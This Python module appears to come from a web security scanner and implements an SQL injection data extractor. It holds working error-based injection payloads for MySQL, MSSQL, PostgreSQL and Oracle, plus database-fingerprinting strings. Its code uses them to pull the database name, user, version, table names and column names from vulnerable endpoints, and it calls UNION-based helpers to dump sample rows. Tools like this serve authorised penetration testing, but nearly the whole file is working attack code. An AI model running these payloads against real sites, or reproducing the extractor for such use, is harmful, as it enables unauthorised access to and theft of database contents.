"""
SQLi data extractor module.
Contains advanced techniques for extracting data from vulnerable databases.
"""

import asyncio
import logging
import re
from typing import Any, Dict, List, Optional, Set, Tuple, Union

import httpx

from src.utils.http_utils import get_headers

from .detectors.types import DatabaseType, SQLiTechnique
from .utils import (
    determine_column_count,
    extract_basic_info,
    extract_columns,
    extract_sample_data,
    extract_tables,
    generate_extraction_queries,
    merge_extraction_results,
)

logger = logging.getLogger(__name__)


class SQLiExtractor:
    """Extract data from SQL injection vulnerabilities using advanced techniques."""

    def __init__(self, client: httpx.AsyncClient, session_manager=None):
        """
        Initialize SQL injection data extractor.

        Args:
            client: HTTPX client for making requests
            session_manager: Optional session manager
        """
        self.client = client
        self.session_manager = session_manager
        self.extraction_timeout = 30  # seconds
        self.max_chars_per_extraction = 50
        self.max_rows_per_extraction = 10
        self.extraction_methods = [
            self._extract_union_based,
            self._extract_error_based,
            self._extract_blind_boolean,
            self._extract_blind_time,
        ]
    
    @staticmethod
    def _sanitize_sql_identifier(identifier: str) -> str:
        """
        Sanitize SQL identifier to prevent second-order SQL injection.
        
        Args:
            identifier: Table or column name from response
        
        Returns:
            Sanitized identifier safe for use in SQL queries
        """
        # Escape single quotes (standard SQL escaping)
        sanitized = identifier.replace("'", "''")
        # Escape backslashes
        sanitized = sanitized.replace("\\", "\\\\")
        return sanitized

    async def extract_data(
        self,
        url: str,
        param: str,
        injection_type: SQLiTechnique,
        db_type: Optional[DatabaseType] = None,
        method: str = "GET",
        json_mode: bool = False,
    ) -> Dict[str, Any]:
        """
        Extract data from a confirmed SQL injection vulnerability.

        Args:
            url: Target URL
            param: Vulnerable parameter
            injection_type: Type of SQL injection
            db_type: Database type if known
            method: HTTP method
            json_mode: Whether to use JSON data

        Returns:
            Dictionary with extracted data
        """
        logger.info(
            f"Attempting data extraction from {url} via {param} ({injection_type.name})"
        )

        result: Dict[str, Any] = {
            "success": False,
            "database_type": db_type.name if db_type else "Unknown",
            "database_name": None,
            "current_user": None,
            "version": None,
            "tables": [],
            "columns": {},
            "sample_data": {},
            "extraction_method": None,
            "evidence": [],
            "errors": [],
        }

        # Try to identify database type if not provided
        if not db_type:
            db_info = await self._identify_database(url, param, method, json_mode)
            if db_info.get("db_type"):
                db_type = db_info["db_type"]
                result["database_type"] = db_type.name

                if db_info.get("version"):
                    result["version"] = db_info["version"]
                    result["evidence"].append(f"Detected version: {db_info['version']}")

        # Select extraction method based on injection type
        if injection_type == SQLiTechnique.UNION_BASED:
            primary_method = self._extract_union_based
        elif injection_type == SQLiTechnique.ERROR_BASED:
            primary_method = self._extract_error_based
        elif injection_type == SQLiTechnique.BOOLEAN_BASED:
            primary_method = self._extract_blind_boolean
        elif injection_type == SQLiTechnique.TIME_BASED:
            primary_method = self._extract_blind_time
        else:
            # Try all methods
            primary_method = None

        try:
            # Try primary method first
            if primary_method:
                extraction_result = await primary_method(
                    url, param, db_type, method, json_mode
                )
                if extraction_result["success"]:
                    merge_extraction_results(result, extraction_result)
                    result["extraction_method"] = primary_method.__name__
                    return result

            # Try all other methods with timeout
            for extract_method in self.extraction_methods:
                if extract_method == primary_method:
                    continue  # Skip the already tried method

                logger.debug(f"Trying extraction method: {extract_method.__name__}")
                try:
                    # Apply timeout to prevent scan hangs
                    extraction_result = await asyncio.wait_for(
                        extract_method(url, param, db_type, method, json_mode),
                        timeout=self.extraction_timeout
                    )
                    if extraction_result["success"]:
                        merge_extraction_results(result, extraction_result)
                        result["extraction_method"] = extract_method.__name__
                        return result
                except asyncio.TimeoutError:
                    error_msg = f"Timeout in {extract_method.__name__} after {self.extraction_timeout}s"
                    logger.warning(error_msg)
                    result["errors"].append(error_msg)
                except Exception as e:
                    error_msg = f"Error in {extract_method.__name__}: {e}"
                    logger.debug(error_msg)
                    result["errors"].append(error_msg)

            logger.warning(f"Failed to extract data from {url} via {param}")
            return result

        except Exception as e:
            error_msg = f"Data extraction error: {e}"
            logger.error(error_msg)
            result["errors"].append(error_msg)
            return result

    async def _identify_database(
        self, url: str, param: str, method: str, json_mode: bool
    ) -> Dict[str, Any]:
        """
        Identify database type and version from error messages and special queries.

        Args:
            url: Target URL
            param: Parameter name
            method: HTTP method
            json_mode: Whether to use JSON data

        Returns:
            Dictionary with database type and version information
        """
        result: Dict[str, Any] = {"db_type": None, "version": None, "evidence": []}

        # Try to identify database from version-specific queries
        for db_type, version_queries in {
            DatabaseType.MYSQL: [("' OR @@version--", r"(\d+\.\d+\.\d+)")],
            DatabaseType.MSSQL: [("' OR @@version--", r"Microsoft SQL Server (\d+)")],
            DatabaseType.POSTGRES: [("' OR version()--", r"PostgreSQL (\d+\.\d+)")],
            DatabaseType.ORACLE: [
                (
                    "' OR banner FROM v$version WHERE rownum=1--",
                    r"Oracle Database (\d+)",
                )
            ],
            DatabaseType.SQLITE: [("' OR sqlite_version()--", r"(\d+\.\d+\.\d+)")],
        }.items():
            for payload, pattern in version_queries:
                try:
                    headers = get_headers(
                        session_manager=self.session_manager, deterministic=True
                    )
                    params = (
                        {param: payload} if method == "GET" and not json_mode else None
                    )
                    data = (
                        {param: payload} if method == "POST" and not json_mode else None
                    )
                    json_data = {param: payload} if json_mode else None

                    if method == "GET":
                        response = await self.client.get(
                            url, params=params, headers=headers
                        )
                    else:
                        response = await self.client.post(
                            url,
                            params=None if json_mode else params,
                            data=data,
                            json=json_data,
                            headers=headers,
                        )

                    # Look for version pattern in response
                    match = re.search(pattern, response.text)
                    if match:
                        result["db_type"] = db_type
                        result["version"] = match.group(1)
                        result["evidence"].append(
                            f"Version detected using payload: {payload}"
                        )
                        return result

                except Exception as e:
                    logger.debug(f"Error during database identification: {e}")

        # Check for error patterns if version extraction failed
        generic_error_payloads = ["'", '"']

        for payload in generic_error_payloads:
            try:
                headers = get_headers(
                    session_manager=self.session_manager, deterministic=True
                )
                params = {param: payload} if method == "GET" and not json_mode else None
                data = {param: payload} if method == "POST" and not json_mode else None
                json_data = {param: payload} if json_mode else None

                if method == "GET":
                    response = await self.client.get(
                        url, params=params, headers=headers
                    )
                else:
                    response = await self.client.post(
                        url,
                        params=None if json_mode else params,
                        data=data,
                        json=json_data,
                        headers=headers,
                    )

                # Check for database-specific error patterns
                for db_type, patterns in {
                    DatabaseType.MYSQL: [r"mysql", r"MariaDB"],
                    DatabaseType.MSSQL: [r"Microsoft SQL Server", r"OLE DB Provider"],
                    DatabaseType.POSTGRES: [r"PostgreSQL", r"pg_"],
                    DatabaseType.ORACLE: [r"ORA-\d+", r"Oracle"],
                    DatabaseType.SQLITE: [r"SQLite"],
                }.items():
                    for pattern in patterns:
                        if re.search(pattern, response.text, re.IGNORECASE):
                            result["db_type"] = db_type
                            result["evidence"].append(
                                f"Database type detected from error pattern: {pattern}"
                            )
                            return result

            except Exception as e:
                logger.debug(f"Error during database error pattern detection: {e}")

        return result

    async def _extract_union_based(
        self,
        url: str,
        param: str,
        db_type: Optional[DatabaseType],
        method: str,
        json_mode: bool,
    ) -> Dict[str, Any]:
        """
        Extract data using UNION-based SQL injection.

        Args:
            url: Target URL
            param: Parameter name
            db_type: Database type if known
            method: HTTP method
            json_mode: Whether to use JSON data

        Returns:
            Dictionary with extracted data
        """
        result: Dict[str, Any] = {
            "success": False,
            "database_name": None,
            "current_user": None,
            "version": None,
            "tables": [],
            "columns": {},
            "sample_data": {},
            "evidence": [],
        }

        # First, determine number of columns in the query result
        columns_count = await determine_column_count(
            self.client,
            url,
            param,
            method,
            json_mode,
            session_manager=self.session_manager,
        )

        if not columns_count:
            logger.debug("Failed to determine column count for UNION-based extraction")
            return result

        logger.debug(f"Detected {columns_count} columns in query result")
        result["evidence"].append(f"UNION query with {columns_count} columns")

        # Generate appropriate extraction queries based on DB type and column count
        extraction_queries = generate_extraction_queries(columns_count, db_type)

        # Extract information using our utility functions
        await extract_basic_info(
            self.client,
            url,
            param,
            method,
            json_mode,
            extraction_queries,
            result,
            session_manager=self.session_manager,
        )

        await extract_tables(
            self.client,
            url,
            param,
            method,
            json_mode,
            extraction_queries,
            result,
            session_manager=self.session_manager,
        )

        await extract_columns(
            self.client,
            url,
            param,
            method,
            json_mode,
            extraction_queries,
            result,
            session_manager=self.session_manager,
        )

        await extract_sample_data(
            self.client,
            url,
            param,
            method,
            json_mode,
            columns_count,
            result,
            session_manager=self.session_manager,
        )

        result["success"] = bool(result["database_name"] or result["tables"])

        return result

    async def _extract_error_based(
        self,
        url: str,
        param: str,
        db_type: Optional[DatabaseType],
        method: str,
        json_mode: bool,
    ) -> Dict[str, Any]:
        """
        Extract data using error-based SQL injection.

        Args:
            url: Target URL
            param: Parameter name
            db_type: Database type if known
            method: HTTP method
            json_mode: Whether to use JSON data

        Returns:
            Dictionary with extracted data
        """
        result: Dict[str, Any] = {
            "success": False,
            "database_name": None,
            "current_user": None,
            "version": None,
            "tables": [],
            "columns": {},
            "sample_data": {},
            "evidence": [],
        }

        # Define database-specific error-based extraction payloads
        extraction_payloads = []

        # MySQL extraction payloads
        if not db_type or db_type == DatabaseType.MYSQL:
            extraction_payloads.extend(
                [
                    # Extract database name
                    (
                        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(SELECT database()),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) AND '1'='1",
                        r"~([^~]*)~",
                        "database_name",
                    ),
                    # Extract current user
                    (
                        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(SELECT user()),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) AND '1'='1",
                        r"~([^~]*)~",
                        "current_user",
                    ),
                    # Extract version
                    (
                        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(SELECT version()),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) AND '1'='1",
                        r"~([^~]*)~",
                        "version",
                    ),
                    # Alternative using extractvalue
                    (
                        "' AND extractvalue(1, concat(0x7e, (SELECT database()), 0x7e)) AND '1'='1",
                        r"XPATH syntax error: '~([^~]*)~'",
                        "database_name",
                    ),
                    (
                        "' AND extractvalue(1, concat(0x7e, (SELECT user()), 0x7e)) AND '1'='1",
                        r"XPATH syntax error: '~([^~]*)~'",
                        "current_user",
                    ),
                ]
            )

        # MSSQL extraction payloads
        if not db_type or db_type == DatabaseType.MSSQL:
            extraction_payloads.extend(
                [
                    # Extract database name using error messages
                    (
                        "' OR 1=CONVERT(int,(SELECT DB_NAME())) AND '1'='1",
                        r"'([^']+)'",
                        "database_name",
                    ),
                    # Extract current user
                    (
                        "' OR 1=CONVERT(int,(SELECT USER_NAME())) AND '1'='1",
                        r"'([^']+)'",
                        "current_user",
                    ),
                    # Extract version
                    (
                        "' OR 1=CONVERT(int,(SELECT @@VERSION)) AND '1'='1",
                        r"Microsoft SQL Server ([\d.]+)",
                        "version",
                    ),
                ]
            )

        # PostgreSQL extraction payloads
        if not db_type or db_type == DatabaseType.POSTGRES:
            extraction_payloads.extend(
                [
                    # Extract database name
                    (
                        "' AND 1=CAST((SELECT current_database()) AS int) AND '1'='1",
                        r"invalid input syntax for (?:type )?integer: \"([^\"]+)\"",
                        "database_name",
                    ),
                    # Extract current user
                    (
                        "' AND 1=CAST((SELECT current_user) AS int) AND '1'='1",
                        r"invalid input syntax for (?:type )?integer: \"([^\"]+)\"",
                        "current_user",
                    ),
                    # Extract version
                    (
                        "' AND 1=CAST((SELECT version()) AS int) AND '1'='1",
                        r"PostgreSQL ([\d.]+)",
                        "version",
                    ),
                ]
            )

        # Oracle extraction payloads
        if not db_type or db_type == DatabaseType.ORACLE:
            extraction_payloads.extend(
                [
                    # Extract database name
                    (
                        "' AND CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE ROWNUM=1)) AND '1'='1",
                        r"ORA-\d+: ([^:]+)",
                        "version",
                    ),
                    # Extract current user
                    (
                        "' AND CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual)) AND '1'='1",
                        r"ORA-\d+: ([^:]+)",
                        "current_user",
                    ),
                ]
            )

        # Try each extraction payload
        for payload, pattern, field in extraction_payloads:
            try:
                headers = get_headers(session_manager=self.session_manager)
                if method.upper() == "GET":
                    params = {param: payload}
                    response = await self.client.get(
                        url, params=params, headers=headers
                    )
                else:
                    if json_mode:
                        json_data = {param: payload}
                        response = await self.client.post(
                            url, json=json_data, headers=headers
                        )
                    else:
                        data = {param: payload}
                        response = await self.client.post(
                            url, data=data, headers=headers
                        )

                # Look for matches in response
                match = re.search(pattern, response.text, re.IGNORECASE)
                if match:
                    result[field] = match.group(1).strip()
                    result["evidence"].append(
                        f"Extracted {field}: {result[field]} using error-based extraction"
                    )
                    logger.debug(
                        f"Found {field} using error-based extraction: {result[field]}"
                    )
                    result["success"] = True

            except Exception as e:
                logger.debug(
                    f"Error during error-based extraction attempt for {field}: {e}"
                )

        # For MySQL/PostgreSQL - try to extract tables
        if (
            not db_type or db_type in [DatabaseType.MYSQL, DatabaseType.POSTGRES]
        ) and result["success"]:
            try:
                # Extract table names (up to 5)
                table_name = None
                for i in range(5):
                    if db_type == DatabaseType.MYSQL:
                        table_payload = f"' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 1 OFFSET {i}),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) AND '1'='1"
                        table_pattern = r"~([^~]*)~"
                    else:  # PostgreSQL
                        table_payload = f"' AND 1=CAST((SELECT tablename FROM pg_tables WHERE schemaname='public' LIMIT 1 OFFSET {i}) AS int) AND '1'='1"
                        table_pattern = (
                            r"invalid input syntax for (?:type )?integer: \"([^\"]+)\""
                        )

                    headers = get_headers(session_manager=self.session_manager)
                    if method.upper() == "GET":
                        params = {param: table_payload}
                        response = await self.client.get(
                            url, params=params, headers=headers
                        )
                    else:
                        if json_mode:
                            json_data = {param: table_payload}
                            response = await self.client.post(
                                url, json=json_data, headers=headers
                            )
                        else:
                            data = {param: table_payload}
                            response = await self.client.post(
                                url, data=data, headers=headers
                            )

                    match = re.search(table_pattern, response.text, re.IGNORECASE)
                    if match and match.group(1).strip():
                        table_name = match.group(1).strip()
                        if table_name not in result["tables"]:
                            result["tables"].append(table_name)
                            result["evidence"].append(f"Found table: {table_name}")
                            logger.debug(
                                f"Found table using error-based extraction: {table_name}"
                            )
                    else:
                        # No match or empty result - no more tables, break explicitly
                        logger.debug(f"No more tables found at offset {i}, stopping table extraction")
                        break  # Exit loop when no more tables found

                    # Extract columns for this table
                    if (
                        table_name and len(result["tables"]) <= 3
                    ):  # Limit to first 3 tables
                        # SECURITY: Sanitize table_name to prevent second-order SQL injection
                        safe_table_name = self._sanitize_sql_identifier(table_name)
                        result["columns"][table_name] = []
                        for j in range(5):  # Get up to 5 columns
                            if db_type == DatabaseType.MYSQL:
                                column_payload = f"' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(SELECT column_name FROM information_schema.columns WHERE table_name='{safe_table_name}' LIMIT 1 OFFSET {j}),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) AND '1'='1"
                                column_pattern = r"~([^~]*)~"
                            else:  # PostgreSQL
                                column_payload = f"' AND 1=CAST((SELECT column_name FROM information_schema.columns WHERE table_name='{safe_table_name}' LIMIT 1 OFFSET {j}) AS int) AND '1'='1"
                                column_pattern = r"invalid input syntax for (?:type )?integer: \"([^\"]+)\""

                            try:
                                if method.upper() == "GET":
                                    params = {param: column_payload}
                                    response = await self.client.get(
                                        url, params=params, headers=headers
                                    )
                                else:
                                    if json_mode:
                                        json_data = {param: column_payload}
                                        response = await self.client.post(
                                            url, json=json_data, headers=headers
                                        )
                                    else:
                                        data = {param: column_payload}
                                        response = await self.client.post(
                                            url, data=data, headers=headers
                                        )

                                match = re.search(
                                    column_pattern, response.text, re.IGNORECASE
                                )
                                if match and match.group(1).strip():
                                    column_name = match.group(1).strip()
                                    if column_name not in result["columns"][table_name]:
                                        result["columns"][table_name].append(
                                            column_name
                                        )
                                        logger.debug(
                                            f"Found column {column_name} for table {table_name}"
                                        )
                                else:
                                    break  # No more columns
                            except Exception as e:
                                logger.debug(
                                    f"Error extracting column at offset {j} for table {table_name}: {e}"
                                )
            except Exception as e:
                logger.debug(f"Error during table extraction: {e}")

        return result

    async def _extract_blind_boolean(
        self,
        url: str,
        param: str,
        db_type: Optional[DatabaseType],
        method: str,
        json_mode: bool,
    ) -> Dict[str, Any]:
        """
        Extract data using boolean-based blind SQL injection.

        Args:
            url: Target URL
            param: Parameter name
            db_type: Database type if known
            method: HTTP method
            json_mode: Whether to use JSON data

        Returns:
            Dictionary with extracted data
        """
        # Implementation will be added in a future update
        return {"success": False}

    async def _extract_blind_time(
        self,
        url: str,
        param: str,
        db_type: Optional[DatabaseType],
        method: str,
        json_mode: bool,
    ) -> Dict[str, Any]:
        """
        Extract data using time-based blind SQL injection.

        Args:
            url: Target URL
            param: Parameter name
            db_type: Database type if known
            method: HTTP method
            json_mode: Whether to use JSON data

        Returns:
            Dictionary with extracted data
        """
        # Implementation will be added in a future update
        return {"success": False}
